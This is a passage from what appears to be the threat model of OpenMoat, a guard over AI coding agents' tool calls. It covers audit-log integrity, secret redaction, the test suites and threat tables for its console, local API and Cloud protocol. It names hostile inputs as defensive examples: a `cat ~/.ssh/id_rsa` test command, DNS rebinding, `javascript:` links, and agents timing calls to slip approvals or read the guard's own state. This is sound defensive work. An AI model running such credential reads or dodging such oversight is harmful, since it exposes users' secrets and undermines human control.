  switch to WAL mode, which SQLite refuses at once while another connection writes,
  is waited for the same way. Opening a log already in WAL mode needs no write lock.
  A guard that still cannot record within the 2 s denies the call (`kernel-error`), as
  before: nothing is let through unrecorded, and the error names the step that failed
  (`open`, `pragma`, `migrate`, `begin`, `chain head`, `append`, `commit`). The tests:
  `concurrent_writers_each_on_its_own_connection_record_one_chain`,
  `writers_creating_the_log_together_all_record`,
  `switching_a_new_log_to_wal_waits_for_a_held_lock`,
  `opening_a_log_in_wal_mode_does_not_wait_for_the_write_lock`,
  `a_record_refused_the_write_lock_names_the_begin_step` and
  `opening_a_missing_log_names_the_open_step`
  (`crates/openmoat-audit/src/store/tests/concurrency.rs`), the wait's own tests in
  `crates/openmoat-audit/src/store/lock_wait.rs`, and end to end
  `concurrent_guards_build_one_chain_that_doctor_verifies`. A machine so loaded that
  one guard waits more than 2 s still gets the deny.
- **Reading OpenMoat's state.** `kernel-self` denies the agent reads of the audit log
  and its key, the lock, `hosts.json`, the approvals, the trust records and the MCP pins, and the host
  sandboxes and `openmoat run` carry those denies. Landlock (`openmoat run` on Linux) only
  grants and cannot deny inside a granted tree, so there `openmoat run` refuses to start
  when a tree it grants (the project, a read root, a `--write` path,
  the temp directory) holds the state directory or lies inside it, symlinks resolved,
  and says to move `MOAT_HOME` out of it. `openmoat run --isolate` starts only where its
  mounts hide the state directory: below the temp directory, which it covers with an
  empty `tmpfs`. The default `~/.moat` is in none of the default grants. `openmoat doctor`
  warns on Linux when the state directory is inside the project, a read root or the
  temp directory.
  `policy.yaml` is readable on purpose: the rules are no secret, and an agent that can
  read them can explain a deny.
- **What a policy signature proves** (ADR-031). That a key the person trusted with
  `openmoat policy trust-key` signed those exact bytes in the namespace of their kind
  (`openmoat-repo-policy` for a repository policy, ADR-037, `openmoat-pack` for a pack,
  ADR-036), so one kind's signature is never taken for the other's, and one made in
  `openmoat-policy`, which earlier releases used for both, for neither; not that the signer meant well. A stolen signing key signs packs the person will
  install, and a trusted key's signed repository policy is trusted wherever
  `require_signed_repo_policy` is on. With it on, a repository policy no trusted key
  signed is not trusted even after `openmoat trust`, so a `trust.json` record cannot widen
  the policy on its own. Verification runs the system `ssh-keygen` found
  through the pinned environment snapshot, so a replaced `ssh-keygen` at that path is
  trusted as `git` is. A signed repository policy is checked on each call in the
  project, which costs an `ssh-keygen` run per trusted signer on each call there.
- **What verifying an export proves.** `openmoat audit verify` shows that every line is
  the event its hash commits to, and that runs of consecutive ids are unbroken
  links. It does not show that the export is complete. Dropping the newest lines,
  or exporting from a truncated log, leaves a file that verifies, and so does
  deleting a middle event, which looks like a filter gap. Only an anchored head
  catches those: a recorded hash that the export must contain. Without `--anchor`,
  `openmoat audit verify` reports the export as not anchored, and `--require-anchor`
  makes that a failure for scripts. The anchor does not
  cover events after it. Anyone can recompute every hash of an export, so off the
  machine whose audit key made its MACs (ADR-101) a verified export is evidence that
  the lines are consistent, not that nobody rewrote them, and it is evidence about the
  log as it was at export time, no more. On that machine `openmoat audit verify` also
  checks each line's MAC: a line rewritten by someone without the key fails, and so
  does a line past the key's start without a MAC, or one naming another key after
  lines this key verified. A file whose every line names another key's id is read as
  another machine's log, and verify says that no line verified with this machine's
  key. Exported cells are the redacted store cells.
  A secret shape that redaction learned after an event was recorded stays in that
  event.
- **What the push check sees.** It looks for token formats with a vendor prefix and
  for brokered values the guard can read (not keychain ones), in the lines a push's
  commits add and in their messages: a secret of no known format, an encoded or split
  value, and anything in a binary file are pushed. It reads the repository when the call
  is decided, so a commit made later on the same command line (`git commit -am x && git
  push`) is not checked, and neither is a push by another program (a script, `curl` to
  the forge's API) or one moved to another repository by a variable an earlier call
  exported. What the remote has is taken from the remote-tracking branches git knows
  of: commits git believes the remote has are not checked again, even if the remote has
  dropped them since. A sample
  token in a project's test data denies the push too; a person pushes it from a terminal.
- **What audit redaction guarantees.** The value of a brokered secret of 8 bytes or
  more never appears verbatim, in any letter case, in a row the proxy records, nor in
  the row of a call the policy decides in `openmoat guard` when the secret has a `file`
  or `env` source the guard can read. Known token formats are removed by pattern. Nothing else is guaranteed: a
  secret OpenMoat does not hold (one only in the agent's environment or files) and of
  no known format is stored as sent; so is a brokered value that was encoded (base64,
  URL escapes), split, or shorter than 8 bytes; a keychain-sourced value, or one from a
  `command` source (which only the proxy runs, ADR-087) or a `mint` source (ADR-118), is not masked in guard rows; values from before a secret was added stay in old rows. The
  matcher's copy of the values is not zeroed when the process exits. Redaction limits
  what the log reveals; it does not stop the secret being sent, which is the policy's
  and the proxy's job.
- **Minted credentials handed to a helper** (ADR-118, preview). A `mint` source keeps the
  person's own credential (a GitHub App key, AWS keys, a Google credential) in the proxy
  and hands the session a narrower one that expires within minutes to an hour. A secret
  with `helper:` puts that minted value into git's or the AWS tools' process, which any
  command of the session can read by starting `openmoat credential` itself. The proxy
  answers only the session's own processes, only for the secret's own host (git), and
  records each answer (`proxy-helper`); a value sent to another host is refused where the
  proxy reads the request, not inside a tunnel it does not open to another allowed host.
  Only a minted value is ever handed to a helper (ADR-141), so a long-lived token cannot
  reach the session that way; Claude Code sessions `openmoat proxy` serves get the
  helpers from their start hook, as `openmoat run` sessions do.
  The agent's own login stays readable to its child commands (ADR-054). GitHub OAuth and
  personal access tokens cannot be narrowed, so they are never minted from.

## 6. How the claims are tested

- **Conformance suite.** `tests/conformance/{attacks,benign,review}.yaml`: one tool
  call per fixture, with the verdict and rule ids the default policy must give. Every
  attack and review fixture names its threat class, every class needs at least one
  attack fixture, and [COVERAGE.md](COVERAGE.md) is generated from them. Every valid
  bypass becomes a fixture before its fix is published.
- **End-to-end tests** run the real binary as a hook in isolated homes: lock drift,
  `ConfigChange`, approvals, install paths, every host's payloads.
- **Latest agents, weekly** (`scripts/ci/latest-agents.sh`): each agent's latest
  release is installed and set up by `openmoat init` in a throwaway home. Claude Code,
  Codex, Gemini CLI, GitHub Copilot CLI, pi, OpenClaw and OpenCode 1 are started against
  a local fake model API, and Hermes Agent's own `hooks test` fires its hook; each must
  send a `cat ~/.ssh/id_rsa` to OpenMoat and have it denied. OpenCode 2 must report
  OpenMoat's plugin active. Cursor's CLI needs an account to run, so only its install,
  `init` and payloads are checked. What each run
  proves and does not: [scripts/ci/latest-agents/README.md](../scripts/ci/latest-agents/README.md).
- **MoatBench mini** ([MOATBENCH.md](MOATBENCH.md)): multi-step attack and benign
  scenarios sent as each agent's hook payloads to the real binary, with a
  scorecard of verdicts, false positives and known gaps.
- **Fuzzing.** `cargo fuzz` targets for the shell path through the engine, policy
  parsing, host payloads, `openmoat allow --always` patterns, the proxy's request
  parser, OpenClaw's JSON5 config, repository policy merging, the MCP gateway's
  framing and routing, `check-diff`'s diff parser, and the Cloud protocol's messages
  (§8), run by hand (CONTRIBUTING "Fuzzing").
- **Differential suite** (`tests/differential/scenarios.yaml`): each scenario runs
  against the hook decision and each host sandbox whose binary is present, and hostile
  project scripts run under `openmoat run`, Claude Code's sandbox and Codex's `openmoat`
  profile on macOS and Linux, with the OS outcome (`EPERM`, `EACCES`, a proxy's 403)
  asserted. CI runs the hook layer and `openmoat run`; the host sandboxes run with the
  pinned Claude Code and Codex binaries (`scripts/ci/host-binaries.sh`), a local fake
  API and no account. [EVIDENCE.md](EVIDENCE.md) is
  the results table, generated from the same file; known gaps are listed there as gaps.
- **Lexer against bash** (`crates/openmoat-core/tests/lexer_vs_bash.rs`): the conformance
  `shell:` lines and a set of quoting and operator cases run under a real bash with an
  empty `PATH`, whose `command_not_found_handle` records each command's argv, and the
  argv is compared with the lexer's words. Lines bash would expand (variables,
  substitutions, globs, braces, `~`) or that use builtins are skipped. It is ignored by
  default and run by hand on Linux (`-- --ignored`).
- **Planned:** the full MoatBench, which measures attack success with and without OpenMoat across live agents ([ROADMAP.md](ROADMAP.md)). Prompt fatigue is measured
  today only by `openmoat report` (reviews per active hour).

## 7. The JavaScript packages (ADR-151)

The pnpm workspace (`packages/*`, `apps/*`, `sdk/js`) builds the interface code: today
`@openmoat/ui` and `@openmoat/console`. What could go wrong is in how it is built and
installed, and, for the console, in what it shows and relays; neither decides a call.

| Threat | What stops it | Proved by |
|---|---|---|
| A dependency swapped or added in the install (a typo-squat, a changed tarball for the same version, an unreviewed upgrade) | `@openmoat/ui` has no dependencies at all. `@openmoat/console` has none of its own at run time: React, React Router and TanStack Query are peer dependencies the host app provides, and its build and test tools are development dependencies. Every one is pinned to an exact version, published at least two weeks before it was added. `pnpm-lock.yaml` is committed with each package's integrity hash, and CI installs with `--frozen-lockfile`, so a lockfile that disagrees with `package.json` fails the run | The `js` job in `ci.yml` |
| Code that runs at install time | pnpm 10 runs no dependency's lifecycle scripts unless the workspace allows them by name; this workspace allows none | The `js` job installs with pnpm's default |
| A CI step taken over through an action tag that moved | Every action in the `js` job is pinned to a full commit SHA, with its version in a comment. The job has read-only repository permissions and checks out without keeping the token (`persist-credentials: false`) | `ci.yml` |
| Data sent out by the build tool | Turborepo's telemetry is off in CI (`TURBO_TELEMETRY_DISABLED`) | `ci.yml` |
| A colour or token change that makes text unreadable, or a component naming a token that does not exist | `packages/ui/scripts/check.mjs`: WCAG 4.5:1 contrast for every text colour on its surfaces in both themes, both themes naming the same tokens, no direct colours in components | `pnpm -w check`, run by the `js` job |

Open:
- `@openmoat/ui` is private and unpublished. When it or the console is published to
  npm, it is to use the same trusted publishing as the SDK, with provenance, before the
  first release.
- No automated update check watches the workspace's dependencies yet.

### Console (`@openmoat/console`)

The console shows what machines decided and relays a person's answer to a held call
(ADR-151, ADR-152 §7). It runs in two hosts: the local console of `openmoat serve`
(loopback, a token for the run, read-only; ADR-066) and OpenMoat Cloud. It reads
everything through one `ConsoleData` interface; the host supplies it, and the HTTP
headers the page is served with. Its assets: the people looking at it, and the held calls
it can answer.

| Threat | What stops it | Proved by |
|---|---|---|
| Script injection from event data: a command line, a file path, a machine or agent name, a rule id or a held call's reason that holds markup, which an agent or a stolen machine token (ADR-152) can choose | Every value from `ConsoleData` is rendered by React as text. No `dangerouslySetInnerHTML`, `innerHTML`, `eval` or `new Function` anywhere in the package; a lint rule (`eslint.config.js`) fails the check on any of them, and on any inline `style` outside the charts' computed geometry. A held call's diff is split into lines and coloured by class, still as text | `test/escaping.test.tsx`: markup in a command, machine, agent, tool, rule, held text and reason shows as characters and makes no element |
| A command shown that the machine never sent in full | A call's text is shown only when the data carries it (`CallText.shown === 'text'`, which a machine sends only with full text turned on, ADR-152 §5); otherwise the console shows the keyed hash's first six digits, or "path not sent" for a file | `test/escaping.test.tsx` ("a metadata-only call never shows text") |
| An answer relayed to a machine that cannot check it, or a Cloud console that appears to answer while the relay (ADR-152 §7) is not built | The relay is PLANNED: the `answerApprovals` capability is off in Cloud by default and always off locally. Even with it on, Approve and Decline show only for a call whose machine says it takes a relayed answer (`Approval.relay`), never for the person's own call (`Approval.own`); every other call shows its machine's own command for exactly that call, `openmoat allow <call-id>`, and "First answer wins". A deny never waits, so it is never listed | `test/approvals.test.tsx` ("the relay is PLANNED"): by default no Approve button and the command instead, in Approvals and the Inbox; with the relay on but a machine that does not take it, still the command; never the person's own call; the local console never answers. `test/daily.test.tsx`: `CLOUD_CAPABILITIES.answerApprovals` is false |
| The wrong held call approved at the machine: with two calls held, a person reads one in the console or on the phone and runs `openmoat allow --last`, which takes the newest review of any session, possibly the other one (an agent can time a second call to be the newest) | Wherever a held call's request id is known (the Inbox's held-call rows, Approvals' detail and list) the console shows and copies `openmoat allow <call-id>` with that call's code, never `--last`; `--last` stays only where no id is known (`allowCommand`). At the machine, `openmoat allow <call-id>` takes only a request signed with this machine's approval key whose id starts with what was given, refuses an unknown, expired, already answered or used id, and an id more than one request starts with; it finds the call's audit row by the request's session, working directory and rules and the gate's own note naming the request at the start of a reason (an agent's text quoted later in a reason does not match), shows that call and asks before approving, with every check `--last` has (person at a terminal, no agent parent, lock drift, `--always` on session-written code, no session id). `openmoat allow` from an agent stays denied (`kernel-self`) | `remote::tests::held` (one id names one call and no other; unknown, expired, answered and ambiguous ids refused; the row is the review the gate wrote, not another session's or a quoted note); e2e `remote_approvals::allow_with_a_call_id_approves_exactly_that_held_call` (two held calls: the id approves only its own; declined at the prompt approves nothing; an answered id is refused) and `allow_with_an_unknown_call_id_is_refused`; `test/approvals.test.tsx` and `test/review-gaps-2.test.tsx` (`allowCommand`: the call's code, `--last` without an id) |
| A spoofed or confused approval: an answer for a different call than the one on screen, a stray click, or a page that tricks a person into approving | Where the relay is on: "Approve once" and "Decline" each need a second click on a separate confirm button that states the machine and the time left. The answer is one `answerApproval` call with exactly the request id and call digest the call was drawn with, and nothing else. The console never decides: the machine checks the approver, the rule, the digest, the expiry and single use, and the console shows the machine's refusal ("Nothing ran") as it came | `test/approvals.test.tsx`: the call carries exactly `{ id, digest, answer }`, once, only after confirming; the A key and Cancel send nothing; a refusal is shown word for word |
| A machine's token revoked by a stray or hijacked click, so its events stop arriving | "Revoke token…" shows only in Cloud mode with `revokeMachines` and the person's `machines.manage`, and opens a dialog that names the machine and what happens; Revoke there is one `revokeMachine` call for exactly that machine. A revoked machine keeps enforcing its own policy; only its reporting stops | `test/machines.test.tsx`: the call carries exactly that machine's id, once, only after confirming; Cancel revokes nothing; neither local mode, the capability off nor a role without `machines.manage` offers it |
| A page reached by a deep link that the role, the workspace or the mode does not allow, showing or changing what it should not | Every page that is not everywhere sits behind one guard (`ConsoleApp`'s `Guard`, from the nav rows and `PAGES`): in the local console a Cloud page renders "This page is in Cloud only" and asks the data nothing; a team page in a Personal workspace, or a page whose capability is off, does not exist; a page the host hid for the role (`hiddenNav`) shows "You don’t have access", the permission and who to ask, and asks the data nothing. Controls inside a page follow the person's `grants` (MCP decisions, New rule, Publish, Revoke, case notes and Resolve). The host still checks every request | `test/daily.test.tsx` ("gating"): every Cloud page in local mode; a Personal workspace; a capability off; a hidden page by its row id and by a page id; a read-only role on MCP and Policies. `the local data never asks the API for a Cloud page`: `createLocalData` rejects Cloud reads and writes without a request |
| A team rule that widens what machines allow, added from the console | The new-rule form offers narrow, review and deny only (`EFFECTS`); there is no allow, and no free policy text is sent. A rule goes into the draft as a shadow rule by default, against the draft's version; nothing reaches a machine until the draft is signed, published and accepted on each machine with `openmoat team update` (ADR-155). The library's "Add" and the rollout's actions are the host's (`onAction`), behind `policies.edit` and `policies.publish` | `test/daily.test.tsx` ("a new rule can only make machines stricter"): the effects are exactly narrow, review and deny; shadow is on; the request carries the draft's version; a conflict is shown and Keep mine sends against the version now; local mode cannot add a rule |
| A safeguard of approvals turned off from the console: self-approval, the signed single-use answer, or relaying a deny | Approval settings show those three as locked, always on; the form sends only who may approve (roles, groups) and the minimum number of approvers, against the settings' version. Which rule ids a machine lets be answered remotely is set on the machine and shown read-only | `test/daily.test.tsx` ("approval settings"): the locked safeguards are disabled; a save carries only the editable fields and the version seen |
| Protection read as off when the machine did not report it, so a person "fixes" what was fine or trusts what was never checked | A machine's protection rows are `null` when not reported and read "not reported by this machine" (Cloud) or "not recorded on this machine" (local), never "off"; only an "off" row shows its command, and every command is a real one. The local API has no endpoint for these rows, so the local console derives the agents' own sandboxes from the inventory and says the rest is not recorded, with `openmoat status` to see it | `test/daily.test.tsx`: `protectionOf` leaves every unknown row `null`; the local Protection tab shows six "not recorded" rows and no "off"; "every command a page shows is a real one" checks each page's commands against `spec/facts/cli.json` |
| A local console left open after `openmoat serve` stopped, or opened with a link without its token, read as live | When the local API answers no more or refuses the token, the whole page becomes "This console stopped" with `openmoat serve` to run again, and says the machine keeps protecting; a link without a token shows the same page | `test/daily.test.tsx` ("stopped"): offline and unauthorised both show it, without the shell |
| Cross-workspace cache leakage: in Cloud, one person with several organisations (or one browser with several tabs) sees one organisation's cached data under another's name, or a change in one reloads or overwrites the other's | Cloud builds one `ConsoleData` per workspace, bound to its organisation's id. The host's `cacheScope` (`['org', orgId]`) prefixes every query key, mutation key and invalidation the console makes, through one key factory (`consoleKeys`, `useConsoleKeys`); a new scope also remounts the screens, so no selection or live list carries over. A test reads the sources and fails on any `useQuery`, `useMutation`, invalidation or cache read that does not take its key from the factory | `test/cache-scope.test.tsx`: two workspaces on one `QueryClient` share no entry and each shows its own data (and without a scope they would share one); revoking a machine in one marks nothing of the other stale; a new scope clears a selection; the source scan, with fixtures that prove it catches a bypass |
| A link in the shell sends the person off-site or runs script: a host bug, or a workspace name, live line or address that came from another tenant's data, puts `javascript:`, `data:`, another origin or a protocol-relative `//host` into a workspace row, a workspace-menu action, the bell or a New item | The shell builds those links only from host-provided addresses that stay in the page's origin (`sameOriginHref`: a path starting with one `/`, or a full http(s) URL whose origin is the page's; control characters and backslashes refused). A row whose address fails is not drawn. Documentation links come from the brand and must be https (`externalHref`) | `test/shell.test.tsx`: "workspace-menu links are built only from same-origin hrefs: javascript:, data:, another host and //host are dropped" |
| Script injection through the shell's host data: a workspace's name or live line ("2 waiting for you"), or the person's name or e-mail, carrying markup | Every one is rendered by React as text, like the screens' data; the shell has no inline style and no HTML sink (the same lint rules) | `test/shell.test.tsx`: "live lines, names and e-mails are rendered as text" |
| The palette shows another workspace's results: a search answered for one organisation shown under another's name on a shared query client | The palette searches through the workspace's own `ConsoleData`, with its key from `consoleKeys` under the workspace's `cacheScope`, so another workspace's cached answer is never read; it lists only what the data returns, so results the role cannot see are left out | `test/shell.test.tsx`: "never shows another workspace’s results: search is filed under the workspace’s cache scope"; the source scan in `test/cache-scope.test.tsx` |
| Brand injection: a white-label host's brand fields (product name, logo, links, colours) used to put HTML, script, a tracking request or a CSS escape on the page | The product name and link labels are rendered as text. A logo address must be same-origin, or a base64 `data:image/…` URL the host opts in to (`allowDataUrl`); an image is never fetched from another origin. Docs, support, status and legal links must be https. A colour must be `#rgb` or `#rrggbb` and is written only onto the shell's wrapper as one of a fixed list of tokens (`BRAND_TOKENS`) through `style.setProperty`, so no other property or `url()` can be set. A field that fails is dropped, never passed through | `test/shell.test.tsx`: "brand injection: markup in the name is text; unsafe logo, links and colours are dropped" and "a non-default brand: no default name or colour leaks into the shell" |
| A lost update: two people edit the same finding, and the later edit silently overwrites the earlier, or a retried answer to a held call counts twice | Marking a finding sends the version the row was drawn with (`ifVersion`); a stale one is refused with a `conflict` naming who changed it and when, nothing is saved, and the page offers "Review" or "Keep mine" (sent against the current version, on purpose). An answer to a held call carries one idempotency key per call and answer, reused by a retry, and the service answers a repeat with the first outcome | `test/versions.test.tsx` |
| A session's taint chain shows what the session read: a secret file's path, a fetched URL or a host, which protocol v1.1 never sends (ADR-153 §3), put on screen by a full-text machine's call text or by a host that fills a rule id with a path | The taint chain is drawn from `TaintLink`s only: each step's kind from a closed list and its rule id, shown only when it fits the protocol's `RuleId` shape (lowercase letters, digits, `-`, `_`, `.`, `:`; no `/`, `~` or space), otherwise as "rule id not shown". The chain never reads the calls' text, even from a machine that sends full text; files written are a count and keyed hashes | `test/daily.test.tsx` ("rule ids and kinds only, even from a full-text machine and a host that put a path where a rule id goes"): a chain with a path and a URL in its rule ids and a path in its kind, beside a full-text call naming both, shows none of them |
| Usage read as complete when it is not: an agent that reports no tokens shown as 0, so a team concludes it used nothing, or a model name used to carry text | Token counts are `null` when not reported and the console writes "not reported" ("not reported by this machine", or "not recorded on this machine" locally), never 0 (ADR-153 §5); with no machine sharing usage the page says how to turn it on (`share: usage`, then `openmoat doctor --accept`), and the Usage page lists which agents report tokens. A model name is shown only in the protocol's `ModelName` shape | `test/daily.test.tsx` ("usage is opt-in"): a session without usage shows no zero; Codex's row reads "not reported"; no machine sharing usage shows how to turn it on; a model name outside the shape is not shown. `test/sample.test.ts`: no sample count is a zero standing for "not reported" |
| A team's MCP decision read as the machines' acceptance: "Mark as approved for the team" taken to mean the changed tool now runs on every machine | Cloud only (`markMcpApproved`, never in local mode). It needs a confirming click that says each machine still holds the tool until someone accepts it there; it is one `decideMcpServer` call against the server's version, and its result says no machine accepted it. Every change card, and the page without one, says "Each machine accepts it with `openmoat mcp accept` at its terminal"; locally the page shows that command | `test/daily.test.tsx` ("MCP"): the result says no machine accepted it; local mode shows the accept command and offers no team decision; a role without `mcp.govern` sees no decision |
| Clickjacking: the console framed by another site, so a click lands on "Approve" | The host serves the page with `Content-Security-Policy: frame-ancestors 'none'` (and `X-Frame-Options: DENY`); the console cannot set headers itself. The two-click confirmation above also means one hijacked click answers nothing | The local console's headers: `openmoat-api`'s `tests::every_response_carries_the_strict_headers_and_no_cookie_or_cors` (Local console, below). **Open** for Cloud: its app's tests must check its own |
| Stale data: a page left open that shows a held call after it expired or was answered elsewhere | Each query is fresh for 15 seconds and reloads when it is opened again; the approvals page reads the clock every second, marks an expired request "expired" and disables its buttons; the machine refuses an expired or used answer whatever the page shows | `test/approvals.test.tsx` ("an expired request cannot be answered from a stale page"). **Open**: no push from the host yet tells an open page that a request was answered elsewhere; until a host streams those, the page shows it at its next reload |

### Local console (`openmoat serve`, `openmoat-api`)

`openmoat serve` serves the console's page, embedded in the binary, and an API on
127.0.0.1 that answers it from this machine's audit log, inventory, held calls, policy
and MCP pins (ADR-066, ADR-157). Its assets: the audit log's contents (what every agent
ran, read and fetched), and the run's token, which reads them. The tests named here are in
`crates/openmoat-api/src/tests.rs` (`api::tests`), `src/views/tests.rs` (`views::tests`),
`crates/openmoat-cli/src/commands/serve/tests.rs` (`serve::tests`),
`crates/openmoat-cli/tests/e2e/serve.rs` and `human_only.rs` (e2e), and
`packages/console/test/local-data.test.ts` (JS).

| Threat | What stops it | Proved by |
|---|---|---|
| DNS rebinding: a page on `evil.example` makes its name resolve to 127.0.0.1 and reads the answers as its own origin | Every request's `Host` must be `127.0.0.1`, `localhost` or `[::1]` with this port (bare only on port 80); any other, none, or two are refused before anything is read, the console's files included | `api::tests::a_host_header_that_is_not_a_loopback_name_of_this_port_is_refused`, `the_console_files_need_no_token_but_pass_every_other_check`; e2e `serve_answers_the_api_only_with_the_token_and_shows_metadata_only` |
| CSRF, or a malicious page in another tab sending requests to the port (a form, an image, `fetch` with `no-cors`) | Only `GET` without a body is served, and nothing changes state; the token is never in a cookie, so a cross-site request carries none. A browser's `Origin` and `Sec-Fetch-Site` must say this server or none: another site's request is 403 even with a leaked token. No response carries `Access-Control-*`, so no other origin can read one | `api::tests::a_request_from_another_site_is_refused_even_with_the_token`, `only_a_get_without_a_body_is_served`, `every_response_carries_the_strict_headers_and_no_cookie_or_cors`; fuzz `api_request` (no 200 that the checks refuse) |
| Token leakage: through an address kept in history, a log or a `Referer`; through the opener's command line, which every user of the machine can list (`ps`); through a cookie another local server receives | The link carries the token in its fragment, which browsers never send; the page removes it from the address and keeps it in the tab's `sessionStorage`. API requests send it only as `Authorization: Bearer`; a `token` in an API address is refused. `Referrer-Policy: no-referrer`. The browser is opened on an owner-only redirect file with its own random name in the state directory, removed after 30 seconds; no cookie is ever set. The token is 32 random bytes, compared in constant time, held only in memory and gone when the process stops | `api::tests::a_token_in_the_address_is_refused`, `every_api_path_needs_the_bearer_token`, `a_401_names_no_token_and_says_where_it_is`; `serve::tests::the_link_carries_the_token_in_its_fragment`; `serve::open::tests`; JS `readToken` tests; e2e (the 401s and the 400) |
| Another local user, or a program of another user, connecting to the port | No token, no API answer; the console's files are public code and hold no data. The server binds 127.0.0.1 or `::1` only, and closes a connection from any other peer | `serve::tests::only_127_0_0_1_and_ipv6_loopback_are_listened_on`; e2e `serve_refuses_any_address_but_loopback_and_a_missing_terminal` |
| An agent reaching the API: starting `serve` itself, or reading the link | `serve` refuses with an agent among its parent processes and without a terminal; the default policy's `kernel-self` rule denies `openmoat serve` to agents, by name, path and inside pty wrappers. The token is printed only to the person's terminal and handed to the browser through a file under `~/.moat`, which `kernel-self` denies to agents. A program running as the person outside an agent's sandbox could already read `~/.moat/audit.db` itself; the server adds no access for it | e2e `human_only::a_human_only_command_started_by_an_agent_is_refused` (`serve`, `serve --full-text --no-open`); the `kernel-self` attack fixtures of ADR-066 |
| A replaced console script running with the token | The console is embedded in the binary at build time, not read from disk, so no file an agent could write is served as a script; `script-src 'self'` and `default-src 'none'` allow nothing else, and nothing is inlined as a `data:` address. Every value is rendered as text (§7, Console) | `openmoat-api` `build.rs` (embedding); `api::tests::every_response_carries_the_strict_headers_and_no_cookie_or_cors`; the console's `test/escaping.test.tsx` |
| Full-text leakage: a command, a path or a server name on screen (a screen share, a browser extension, a shoulder) when the person did not ask for it | Metadata only by default, as Cloud: calls, sessions and MCP servers are keyed hashes under a key made for the run; the masked text, tool names and server names only with `--full-text`, which the person types. What the machine does not record (taint, usage, repositories) is `null`, not a zero | `views::tests::metadata_only_shows_no_call_text_path_or_server_name` (every endpoint), `full_text_shows_the_masked_call_and_the_names`, `hashes_are_keyed_by_the_run`; e2e `serve_full_text_shows_the_masked_calls` |
| A forged held call shown as waiting | Only requests signed with this machine's approval key are listed, as `openmoat approvals listen` sends only those (`remote/pending.rs`); the console cannot answer one | `remote/pending.rs`; JS "refuses every change" |
| A request head built to confuse the parser, or a parameter to exhaust it | `httparse`; heads up to 8 KiB, 5 seconds, 8 connections; a header that decides access or a parameter given twice is 400; every endpoint takes only its own parameters, each checked (ranges, verdicts, a limit of 1 to 200, a 200-character search, ids of a fixed shape); a page of decisions scans at most 5,000 events | `api::tests::unknown_paths_and_parameters_are_refused_before_anything_is_read`, `a_malformed_or_partial_head_is_refused_or_waited_for`; fuzz `api_request` |

Open: answering a held call from the browser is not offered (ADR-157 decision 6); a
browser extension with access to every page can read the page and its `sessionStorage`
like any other site's, which `--full-text` off limits to metadata.

## 8. The Cloud protocol

OpenMoat Cloud is the optional control plane of ADR-148. The messages a machine may
send to it, or read from it, are defined in the `openmoat-protocol` crate (ADR-152,
[spec/protocol/README.md](../spec/protocol/README.md)).

**Status:** the messages of v1.0 to v1.4, their checks and their tests exist.
`openmoat cloud enrol`, `leave` and `status` and the Cloud sink of `openmoat audit
deliver` and CI's `openmoat policy check-diff --deliver` are built
([§8.1](#81-the-cloud-client)), and so are the `console` approvals channel (ADR-181) and
`openmoat team update --from <url>` (ADR-155). The table below says what the
crate itself enforces; §8.1 what the client adds.

Assets:

| # | Asset |
|---|---|
| C1 | What agents did on a machine: command lines, paths, hosts, file contents and secrets, which the local audit log keeps and Cloud should not see by default |
| C2 | The organisation key: the HMAC-SHA-256 key under which commands and sessions are hashed; with it, a guess can be tested against a hash |
| C3 | Approvals of held calls: an answer that lets a held call run |
| C4 | Team bundles: the team's rules, which a machine applies |
| C5 | The machine's token and the enrolment device code, which authenticate a machine to Cloud |
| C6 | The machine's own computer name, which enrolment sends |

Attackers:

- **A compromised Cloud:** it reads everything machines send, and sends any message to
  them.
- **A network attacker** between a machine and Cloud.
- **A malicious administrator of the organisation:** they hold the organisation key and
  the team's signing key, and may be an allowed approver.
- **A replayer:** someone who sends a real approval answer again, or for another call.
- **A downgrader:** someone who sends or asks for an older or unknown protocol version.

| Attack | What the crate enforces | Proved by | Still open |
|---|---|---|---|
| A compromised Cloud reads what agents did (C1) | A metadata-only event holds no text. The command and the session are a `CommandHash` and a `SessionHash`, which a sender can make only by HMAC under the organisation key. The agent is an `AgentId`, built only from a `&'static str` (the host specs' ids). The rest are enums, numbers and rule ids. Every object refuses unknown fields (`deny_unknown_fields`). Full text is built only through a `Mask` | `src/tests/metadata.rs`: `a_metadata_only_batch_carries_no_text_of_any_call` (ten action shapes carrying a token, a path and a host), `a_metadata_event_with_a_text_field_is_refused`, `text_does_not_fit_any_metadata_value`; `src/tests/shapes.rs`; the `protocol_messages` fuzz target's metadata check | Rule ids come from the policy, so a rule a person or team named after a host or path sends that name. Equal commands hash equal, so Cloud learns that two machines ran the same command. Full text is opt-in per machine, through a pinned `delivery.yaml` and `doctor --accept`: that setting and the `Mask` over the audit log's masking are still to be built ([spec: Open items](../spec/protocol/README.md#open-items)) |
| A compromised Cloud tests guesses against the hashes (C2) | The hashes are HMAC-SHA-256 under an `OrgKey`. `OrgKey` never shows its bytes: there is no accessor, and its `Debug` prints `OrgKey(..)`. Commands and sessions are hashed under separate domain prefixes | `keyed_hashes_group_equal_calls_and_need_the_key` | Anyone holding the key can test guesses, and every enrolled machine holds it. For a `cloud_held` organisation (Personal, Teams; ADR-156) Cloud holds it too, encrypted; see §8.1. Rotating the key makes old and new hashes incomparable |
| A compromised Cloud forges or redirects an approval (C3) | An answer names the request id and the call digest, and `ApprovalAnswer::answers` / `for_request` accept it only for the request with both. A request carries no verdict, so a `deny` is never sent for approval | `an_answer_is_bound_to_the_request_and_its_digest` | The approver allowlist, the rule check, the signed record under the machine's approval key, the expiry and use-once are ADR-078's checks on the machine. The `console` channel (ADR-181) hands each Cloud answer to the same listener, which refuses an answer for a request this machine did not sign or no longer holds, or for another call digest, from an approver not on the allowlist, after expiry, or approving a `deny_only` request; with `approvals_needed` above 1 the listener and the guard both count different allowed approvers. Cloud is still trusted to say which member answered: a compromised Cloud can approve a call the machine held, within those checks, never one it did not hold |
| A replayed approval (C3) | An answer for another request id, or for another call under the same id, does not answer the request | `an_answer_is_bound_to_the_request_and_its_digest`; the CLI's `remote/tests/relayed.rs` (`an_expired_or_replayed_answer_is_worth_nothing`, `another_calls_answer_is_refused`) | Use-once and expiry are the machine's replay store and the guard's checks (ADR-078), not this crate's; the `console` channel goes through them as the Telegram channel does |
| Four eyes bypassed with one account, or by a stale answer file (C3) | v1.5 carries one `ApprovalAnswer` per member in `ApprovalAnswers`; the machine counts them | the CLI's `remote/tests/four_eyes.rs` (`one_approval_of_two_leaves_the_call_held`, `an_answer_naming_fewer_approvers_than_needed_is_not_used`) | A compromised Cloud can name two allowed member ids; four eyes protects against one taken-over member account, not against Cloud (ADR-181) |
